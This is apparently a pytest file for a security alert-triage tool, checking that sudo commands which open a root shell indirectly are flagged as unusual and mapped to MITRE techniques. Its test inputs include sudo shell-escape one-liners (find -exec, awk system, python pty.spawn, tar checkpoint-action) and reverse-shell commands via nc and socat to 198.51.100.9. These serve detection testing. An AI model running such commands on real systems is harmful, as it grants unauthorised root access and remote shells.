"""5402 S_root_shell: sudo gọi shell gián tiếp (find -exec, awk system, python -c …) phải chọn B2, không B_unknown.

Lab 2026-12-22, job #329: `sudo find /tmp -maxdepth 0 -exec /bin/sh -c id ;` → B_unknown và mapper chặn
T1548.003 với lý do routine_sudo, trong khi CODE_FACTS đã gắn ★ "sudo mở shell root" cho cùng lệnh.
"""
import time

import pytest

import playbooks
from mitre_mapper import map_window_mitre

B2 = "B2_unusual_sudo_command_or_context"


def _group(command, user="alice"):
    log = (f"Dec 22 19:07:54 host sudo:    {user} : TTY=pts/0 ; PWD=/home/{user} ; USER=root ; "
           f"COMMAND={command}")
    return {"rule_id": "5402", "agent_id": "001", "group_key": "g1", "count": 1, "max_level": 3,
            "srcuser": user, "dstuser": "root", "command": command, "sample_log": log,
            "sample_timestamp": "2026-12-22T12:07:54.293+0000", "mitre": ["T1548.003"]}


def _finding(command):
    return playbooks.window_playbook_findings({"groups": [_group(command)]}, playbooks.get_playbook)[0]


@pytest.mark.parametrize("command", [
    "/usr/bin/find /tmp -maxdepth 0 -exec /bin/sh -c id ;",
    "/usr/bin/find . -execdir bash ;",
    "/usr/bin/awk BEGIN {system(\"/bin/sh\")}",
    "/usr/bin/python3 -c import pty; pty.spawn(\"/bin/bash\")",
    "/usr/bin/python3.12 -c import os; os.system('sh')",
    "/usr/bin/perl -e exec \"/bin/sh\";",
    "/usr/bin/ruby -e exec '/bin/sh'",
    "/usr/bin/vim -c :!/bin/sh",
    "/usr/bin/tar -cf /dev/null /dev/null --checkpoint=1 --checkpoint-action=exec=/bin/sh",
    "/usr/bin/nc -e /bin/sh 198.51.100.9 4444",
    "/usr/bin/socat TCP:198.51.100.9:4444 EXEC:/bin/bash",
    "/usr/bin/busybox sh",
    "/usr/bin/nohup bash",
    "/usr/bin/timeout 60 /bin/bash",
    "/usr/sbin/chroot /mnt /bin/bash",
    # đã bắt được từ trước, không được mất
    "/bin/bash", "/usr/bin/env bash", "/bin/su -",
])
def test_indirect_root_shell_selects_b2(command):
    finding = _finding(command)
    assert finding["signals"]["S_root_shell"]["answer"] == "yes"
    assert finding["branch_id"] == B2


@pytest.mark.parametrize("command", [
    "/usr/bin/find / -name bash -type f",
    "/usr/bin/find /var/log -name *.gz -exec rm {} ;",
    "/usr/bin/find /opt -exec /opt/clean.sh ;",
    "/usr/bin/awk -F: {print $1} /etc/hosts",
    "/usr/bin/python3 /opt/deploy.sh.py",
    "/usr/bin/python3 -c print('ssh')",
    "/usr/bin/python3 manage.py migrate",
    "/usr/bin/vim /etc/bash.bashrc",
    "/usr/bin/tar czf /backup/sh.tgz /opt",
    "/usr/bin/nc -zv 10.0.0.5 22",
    "/usr/bin/timeout 60 /opt/run.sh",
    "/usr/bin/rsync -e ssh /a /b",
    "/usr/bin/ls -l /bin/bash",
    "/usr/bin/docker exec -it web /bin/bash",
    "/usr/bin/apt install zsh",
    "/usr/bin/systemctl restart ssh",
])
def test_benign_commands_do_not_look_like_root_shell(command):
    assert _finding(command)["signals"]["S_root_shell"]["answer"] == "no"


def test_job_329_mitre_is_not_suppressed_as_routine_sudo():
    group = _group("/usr/bin/find /tmp -maxdepth 0 -exec /bin/sh -c id ;")
    aggregate = {"groups": [group]}
    findings = playbooks.window_playbook_findings(aggregate, playbooks.get_playbook)
    mapping = map_window_mitre(aggregate, findings)
    tiers = {t["id"]: t["tier"] for t in mapping["techniques"]}
    assert tiers == {"T1059.004": "evidence", "T1548.003": "hypothesis"}
    assert not [s for s in mapping["suppressed"] if s["reason"] == "routine_sudo"]


def test_long_command_is_linear():
    start = time.perf_counter()
    for head in ("/usr/bin/find ", "/usr/bin/timeout ", "/usr/bin/python3 -c "):
        _finding(head + "a -exec " * 4000)
    assert time.perf_counter() - start < 2
